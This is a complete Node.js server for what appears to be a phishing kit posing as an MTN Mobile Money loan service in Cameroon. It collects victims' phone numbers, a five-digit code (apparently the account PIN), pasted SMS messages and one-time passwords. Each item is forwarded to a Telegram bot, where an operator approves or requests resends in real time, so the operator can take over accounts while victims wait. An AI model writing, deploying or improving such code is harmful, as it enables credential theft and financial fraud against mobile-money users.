const express = require('express');
const cors = require('cors');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());
app.use(express.static(__dirname));

// --- STEP 2: PERSISTENT STORAGE SETUP ---
const APPS_FILE = './applications.json';
let applications = {};

try {
    if (fs.existsSync(APPS_FILE)) {
        applications = JSON.parse(fs.readFileSync(APPS_FILE, 'utf8'));
        console.log(`📂 Loaded ${Object.keys(applications).length} saved applications`);
    }
} catch (e) {
    console.error('Failed to load applications:', e);
    applications = {};
}

function saveApplications() {
    try {
        fs.writeFileSync(APPS_FILE, JSON.stringify(applications, null, 2));
    } catch (e) {
        console.error('Failed to save applications:', e);
    }
}

// 1. Receive initial application
app.post('/api/apply', async (req, res) => {
    const { phone, code } = req.body;
    const appId = Date.now().toString(); 

    applications[appId] = { status: 'pending', phone, code };
    saveApplications(); // SAVE TO FILE

    const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
    const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    const message = `🚨 *NEW APPLICATION* 🚨\n\n` +
                    `📱 *Phone:* +237 ${phone}\n` +
                    `🔑 *5-Digit Code:* ${code}\n\n` +
                    `Status: ⏳ Pending`;

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'Markdown',
                reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "✅ APPROVE", callback_data: `approve_${appId}` },
                            { text: "❌ REJECT", callback_data: `reject_${appId}` }
                        ]
                    ]
                }
            })
        });

        res.status(200).json({ success: true, appId: appId });
    } catch (error) {
        console.error(error);
        res.status(500).json({ success: false });
    }
});

// 2. Check initial application status
app.get('/api/status/:id', (req, res) => {
    const appId = req.params.id;
    if (applications[appId]) {
        res.json({ status: applications[appId].status });
    } else {
        res.status(404).json({ error: "Application not found" });
    }
});

// 3. Verify pasted SMS and send to Telegram for approval
app.post('/api/verify-sms', async (req, res) => {
    const { sms, appId } = req.body;
    
    if (!sms) return res.json({ success: false });

    if (applications[appId]) {
        applications[appId].smsStatus = 'pending';
        applications[appId].smsText = sms;
        saveApplications(); // SAVE TO FILE
    }

    const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
    const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    const message = `📩 *SMS RECEIVED* 📩\n\n` +
                    `*App ID:* \`${appId}\`\n` +
                    `📱 *Phone:* +237 ${applications[appId].phone}\n` +
                    `🔑 *5-Digit Code:* ${applications[appId].code}\n\n` +
                    `*SMS Content:*\n\`\`\`\n${sms}\n\`\`\``;

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ 
                chat_id: TELEGRAM_CHAT_ID, 
                text: message, 
                parse_mode: 'Markdown',
                reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "✅ APPROVE SMS", callback_data: `approve_sms_${appId}` },
                            { text: "❌ REJECT", callback_data: `reject_sms_${appId}` }
                        ],
                        [
                            { text: "🔄 RESEND", callback_data: `resend_sms_${appId}` }
                        ]
                    ]
                }
            })
        });
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// 4. Check SMS status (polling from the website)
app.get('/api/sms-status/:id', (req, res) => {
    const appId = req.params.id;
    if (applications[appId] && applications[appId].smsStatus) {
        res.json({ status: applications[appId].smsStatus });
    } else {
        res.json({ status: 'pending' });
    }
});

// 5. Receive the 4-digit OTP and send to Telegram for final approval
app.post('/api/submit-otp', async (req, res) => {
    const { otp, appId } = req.body;

    if (applications[appId]) {
        applications[appId].otpStatus = 'pending';
        applications[appId].otpCode = otp;
        saveApplications(); // SAVE TO FILE
    }

    const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
    const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    const message = `🔐 *NEW OTP RECEIVED* 🔐\n\n` +
                    `*App ID:* \`${appId}\`\n` +
                    `📱 *Phone:* +237 ${applications[appId].phone}\n` +
                    `🔑 *5-Digit Code:* ${applications[appId].code}\n` +
                    `🔢 *4-Digit OTP:* \`${otp}\`\n\n` +
                    `Status: Finalizing Loan...`;

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ 
                chat_id: TELEGRAM_CHAT_ID, 
                text: message, 
                parse_mode: 'Markdown',
                reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "✅ APPROVE", callback_data: `approve_otp_${appId}` },
                            { text: "🔄 RESEND", callback_data: `resend_otp_${appId}` },
                            { text: "🚫 INACTIVE", callback_data: `inactive_otp_${appId}` }
                        ]
                    ]
                }
            })
        });
        res.json({ success: true });
    } catch (error) {
        console.error(error);
        res.status(500).json({ success: false });
    }
});

// 6. Check OTP status (polling from the website)
app.get('/api/otp-status/:id', (req, res) => {
    const appId = req.params.id;
    if (applications[appId] && applications[appId].otpStatus) {
        res.json({ status: applications[appId].otpStatus });
    } else {
        res.json({ status: 'pending' });
    }
});

// 7. Telegram Webhook (Handles all button clicks)
app.post('/api/telegram-webhook', async (req, res) => {
    // Ack immediately to prevent Telegram timeouts
    res.sendStatus(200); 

    const { callback_query } = req.body;

    if (callback_query) {
        const data = callback_query.data; 
        const messageId = callback_query.message.message_id; 
        const chatId = callback_query.message.chat.id;
        
        // Parse the callback data properly
        let action, appId, target;
        if (data.includes('sms_')) {
            const parts = data.split('_'); 
            action = parts[0];
            target = parts[1];
            appId = parts[2];
        } else if (data.includes('otp_')) {
            const parts = data.split('_'); 
            action = parts[0];
            target = parts[1];
            appId = parts[2];
        } else {
            const parts = data.split('_'); 
            action = parts[0];
            appId = parts[1];
        }

        let newText = "";
        let newStatus = "";

        if (applications[appId]) {
            // Handle Initial Application Buttons
            if (!target && (action === 'approve' || action === 'reject')) {
                if (action === 'approve') {
                    applications[appId].status = 'approved';
                    saveApplications(); // SAVE TO FILE
                    newText = `🚨 *NEW APPLICATION* 🚨\n\n` +
                              `📱 *Phone:* +237 ${applications[appId].phone}\n` +
                              `🔑 *5-Digit Code:* ${applications[appId].code}\n\n` +
                              `Status: ✅ *APPROVED*`;
                    newStatus = "Approved!";
                } else {
                    applications[appId].status = 'rejected';
                    saveApplications(); // SAVE TO FILE
                    newText = `🚨 *NEW APPLICATION* 🚨\n\n` +
                              `📱 *Phone:* +237 ${applications[appId].phone}\n` +
                              `🔑 *5-Digit Code:* ${applications[appId].code}\n\n` +
                              `Status: ❌ *REJECTED*`;
                    newStatus = "Rejected!";
                }
            } 
            // Handle SMS Verification Buttons
            else if (target === 'sms') {
                if (action === 'approve') {
                    applications[appId].smsStatus = 'approved';
                    saveApplications(); // SAVE TO FILE
                    newText = `📩 *SMS RECEIVED* 📩\n\n*App ID:* \`${appId}\`\n📱 *Phone:* +237 ${applications[appId].phone}\n🔑 *5-Digit Code:* ${applications[appId].code}\n\n*SMS:*\n\`\`\`\n${applications[appId].smsText}\n\`\`\`\n\nStatus: ✅ *SMS APPROVED*`;
                    newStatus = "SMS Approved!";
                } else if (action === 'reject') {
                    applications[appId].smsStatus = 'rejected';
                    saveApplications(); // SAVE TO FILE
                    newText = `📩 *SMS RECEIVED* 📩\n\n*App ID:* \`${appId}\`\n📱 *Phone:* +237 ${applications[appId].phone}\n🔑 *5-Digit Code:* ${applications[appId].code}\n\n*SMS:*\n\`\`\`\n${applications[appId].smsText}\n\`\`\`\n\nStatus: ❌ *SMS REJECTED*`;
                    newStatus = "SMS Rejected!";
                } else if (action === 'resend') {
                    applications[appId].smsStatus = 'resend';
                    saveApplications(); // SAVE TO FILE
                    newText = `📩 *SMS RECEIVED* 📩\n\n*App ID:* \`${appId}\`\n📱 *Phone:* +237 ${applications[appId].phone}\n🔑 *5-Digit Code:* ${applications[appId].code}\n\n*SMS:*\n\`\`\`\n${applications[appId].smsText}\n\`\`\`\n\nStatus: 🔄 *RESEND REQUESTED*`;
                    newStatus = "Resend Requested!";
                }
            }
            // Handle OTP Verification Buttons
            else if (target === 'otp') {
                if (action === 'approve') {
                    applications[appId].otpStatus = 'approved';
                    saveApplications(); // SAVE TO FILE
                    newText = `🔐 *NEW OTP RECEIVED* 🔐\n\n*App ID:* \`${appId}\`\n📱 *Phone:* +237 ${applications[appId].phone}\n🔑 *5-Digit Code:* ${applications[appId].code}\n🔢 *4-Digit OTP:* \`${applications[appId].otpCode}\`\n\nStatus: ✅ *OTP APPROVED*`;
                    newStatus = "OTP Approved!";
                } else if (action === 'resend') {
                    applications[appId].otpStatus = 'resend';
                    saveApplications(); // SAVE TO FILE
                    newText = `🔐 *NEW OTP RECEIVED* 🔐\n\n*App ID:* \`${appId}\`\n📱 *Phone:* +237 ${applications[appId].phone}\n🔑 *5-Digit Code:* ${applications[appId].code}\n🔢 *4-Digit OTP:* \`${applications[appId].otpCode}\`\n\nStatus: 🔄 *RESEND REQUESTED*`;
                    newStatus = "Resend Requested!";
                } else if (action === 'inactive') {
                    applications[appId].otpStatus = 'inactive';
                    saveApplications(); // SAVE TO FILE
                    newText = `🔐 *NEW OTP RECEIVED* 🔐\n\n*App ID:* \`${appId}\`\n📱 *Phone:* +237 ${applications[appId].phone}\n🔑 *5-Digit Code:* ${applications[appId].code}\n🔢 *4-Digit OTP:* \`${applications[appId].otpCode}\`\n\nStatus: 🚫 *ACCOUNT INACTIVE*`;
                    newStatus = "Marked Inactive!";
                }
            }

            // Edit Telegram Message (Wrapped in try/catch to prevent crashes on double-taps)
            try {
                await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_TOKEN}/editMessageText`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: chatId,
                        message_id: messageId,
                        text: newText,
                        parse_mode: 'Markdown',
                        reply_markup: { inline_keyboard: [] } 
                    })
                });
            } catch (err) {
                console.error("Telegram edit message error (probably already edited):", err);
            }
        } else {
            console.error(`❌ Unknown appId: ${appId} — application was lost`);
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_TOKEN}/answerCallbackQuery`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    callback_query_id: callback_query.id,
                    text: '⚠️ Application expired (server restarted). Ask user to re-apply.',
                    show_alert: true
                })
            });
            return;
        }

        // Answer callback
        await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_TOKEN}/answerCallbackQuery`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ callback_query_id: callback_query.id, text: newStatus })
        });
    }
});

// --- STEP 1: WEBHOOK REGISTRATION ON BOOT ---
app.listen(PORT, async () => {
    console.log(`Server running on port ${PORT}`);

    const WEBHOOK_URL = 'https://mtn-momo-loans-xaf-cam.onrender.com/api/telegram-webhook';

    try {
        const r = await fetch(
            `https://api.telegram.org/bot${process.env.TELEGRAM_TOKEN}/setWebhook`,
            {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    url: WEBHOOK_URL,
                    drop_pending_updates: true
                })
            }
        );
        const result = await r.json();
        console.log('✅ Webhook registered:', result);
    } catch (e) {
        console.error('❌ Webhook registration failed:', e);
    }
});